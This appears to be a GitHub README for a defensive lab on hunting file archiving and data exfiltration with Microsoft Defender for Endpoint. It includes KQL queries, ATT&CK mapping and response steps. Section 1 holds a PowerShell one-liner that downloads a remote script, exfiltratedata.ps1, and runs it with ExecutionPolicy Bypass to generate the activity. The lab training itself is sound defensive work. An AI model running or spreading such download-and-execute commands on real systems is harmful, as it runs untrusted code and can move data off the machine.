# MDE Exfiltration Hunt Lab

**Tagline:** Reproducible Microsoft Defender for Endpoint (MDE) investigation scenario focused on suspicious archiving and data exfiltration activity.

## ⚠️ Lab Safety & Scope

- This lab is for **defensive education and blue-team investigation practice only**.
- Use **isolated lab VMs** that you personally own and control.
- **Never** run attack or exfiltration tooling on production or third‑party systems.
- Use **strong, unique credentials**. *Do not* use `labuser/Cyberlab123!` or any trivial password; internet‑exposed VMs are routinely brute‑forced.

## Scenario: "PIP'd Employee Exfiltration"

An employee, **John Doe**, is on a performance improvement plan (PIP). He has admin rights on his corporate device `windows-target-1`. Management suspects John may compress sensitive files and exfiltrate them to a private destination.

You will investigate using **Microsoft Defender for Endpoint (MDE)** telemetry to determine whether archiving and exfiltration occurred, identify the processes, files, network destinations involved, and document response actions.

---

## 1) Prepare the VM & Onboard to MDE

1. Create a Windows VM (e.g., Windows 10/11 or Server) and onboard it to **MDE** per Microsoft guidance.
2. Ensure the device name is (or is mapped as) `windows-target-1` for consistency.
3. Use **strong credentials**. Avoid any common or published passwords.

> ✅ Confirm that MDE is receiving telemetry by checking tables like `DeviceProcessEvents`, `DeviceFileEvents`, and `DeviceNetworkEvents` in Advanced Hunting.

### (Optional) Trigger Activity for the Lab
> Use this **at your own risk** and only in an isolated lab you control. This pulls a public lab script used for training scenarios.

Open **PowerShell as Administrator** on `windows-target-1` *after* onboarding to MDE:

```powershell
Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/joshmadakor1/lognpacific-public/refs/heads/main/cyber-range/entropy-gorilla/exfiltratedata.ps1' -OutFile 'C:\programdata\exfiltratedata.ps1'; cmd /c powershell.exe -ExecutionPolicy Bypass -File C:\programdata\exfiltratedata.ps1
```

This may generate archiving and outbound network behaviors for you to hunt. **Do not** run outside of your lab.

---

## 2) Data Collection Checklist

Confirm these MDE tables contain recent records for `windows-target-1`:

- `DeviceProcessEvents`
- `DeviceFileEvents`
- `DeviceNetworkEvents`

If data is missing, verify onboarding, sensor health, and time synchronization.

---

## 3) Data Analysis (KQL)

Use Advanced Hunting and the provided KQL queries in [`detections/kql/`](detections/kql) to explore process, file, and network activity.

### A. Archive Process Discovery

```kusto
// detections/kql/archive-process-discovery.kql
let archive_applications = dynamic(["winrar.exe", "7z.exe", "winzip32.exe", "peazip.exe", "Bandizip.exe", "UniExtract.exe", "POWERARC.EXE", "IZArc.exe", "AshampooZIP.exe", "FreeArc.exe"]);
let VMName = "windows-target-1";
DeviceProcessEvents
| where FileName has_any(archive_applications)
| where DeviceName == VMName
| order by Timestamp desc
```

### B. Correlate File Events Around a Specific Time

```kusto
// detections/kql/file-activity-window.kql
let specificTime = datetime(2024-10-15T19:00:48.5615171Z);
let VMName = "windows-target-1";
DeviceFileEvents
| where Timestamp between ((specificTime - 1m) .. (specificTime + 1m))
| where DeviceName == VMName
| order by Timestamp desc
```

### C. Correlate Network Events Around the Same Time

```kusto
// detections/kql/network-activity-window.kql
let VMName = "windows-target-1";
let specificTime = datetime(2024-10-15T19:00:48.5615171Z);
DeviceNetworkEvents
| where Timestamp between ((specificTime - 2m) .. (specificTime + 2m))
| where DeviceName == VMName
| order by Timestamp desc
```

> Tip: When you identify a suspicious timestamp from process activity, pivot into file/network tables ±1–2 minutes to build a **timeline**.

---

## 4) Investigation & MITRE ATT&CK

- Map any confirmed behaviors to ATT&CK techniques:
  - **T1560 – Archive Collected Data**
  - **T1041 – Exfiltration Over C2 Channel** (or other relevant exfil techniques)
- Expand your queries to include parent/child process relationships, command line parameters, and destination IP/port/domain.

See [`docs/guide.md`](docs/guide.md) for an extended walkthrough.

---

## 5) Response Actions

If indicators are suspicious or confirmed malicious, consider:

- Isolate the device from the network.
- Collect forensic artifacts (memory, disk, relevant logs).
- Block binaries or hashes via MDE indicators.
- Revoke tokens/credentials involved.
- Reset compromised accounts.
- Initiate IR procedures and leadership communications.

Document actions taken and rationale.

---

## 6) Documentation Template

Use [`docs/report-template.md`](docs/report-template.md) to record your **Timeline**, **Findings**, **Root Cause**, **Scope**, and **Response**. Save your completed report in `reports/YYYY-MM-DD-incident.md`.

---

## 7) Continuous Improvement

Capture lessons learned in [`docs/improvements.md`](docs/improvements.md):
- What controls could have prevented this?
- What detections should be tuned or added?
- What playbook steps can be automated?

---

## Quick Start

```bash
# Clone and explore
git clone https://github.com/yourname/mde-exfiltration-hunt-lab.git
cd mde-exfiltration-hunt-lab

# View KQL queries
ls detections/kql

# Read the hands-on guide
cat docs/guide.md
```

## Repo Contents

- `detections/kql/*.kql` – Ready-to-run KQL for Advanced Hunting
- `docs/` – Step-by-step guide, report template, improvements log
- `examples/` – Place sample telemetry exports (sanitized) here
- `reports/` – Put your completed incident report(s) here
- `architecture.mmd` – Mermaid diagram referenced in README
- `.github/` – Issue templates and CI (lint checks)
- `SECURITY.md`, `CODE_OF_CONDUCT.md`, `CONTRIBUTING.md`, `LICENSE`, `CHANGELOG.md`

---

## Architecture

```mermaid
flowchart TD
  A[User triggers lab activity on windows-target-1] --> B[MDE Sensor Collects Telemetry]
  B --> C[Advanced Hunting: DeviceProcessEvents]
  B --> D[Advanced Hunting: DeviceFileEvents]
  B --> E[Advanced Hunting: DeviceNetworkEvents]
  C & D & E --> F[Analyst Correlation & Timeline]
  F --> G[Findings + ATT&CK Mapping]
  G --> H[Response Actions]
  H --> I[Lessons Learned & Detection Tuning]
```

---

## License

This project is released under the MIT License. See [LICENSE](LICENSE).
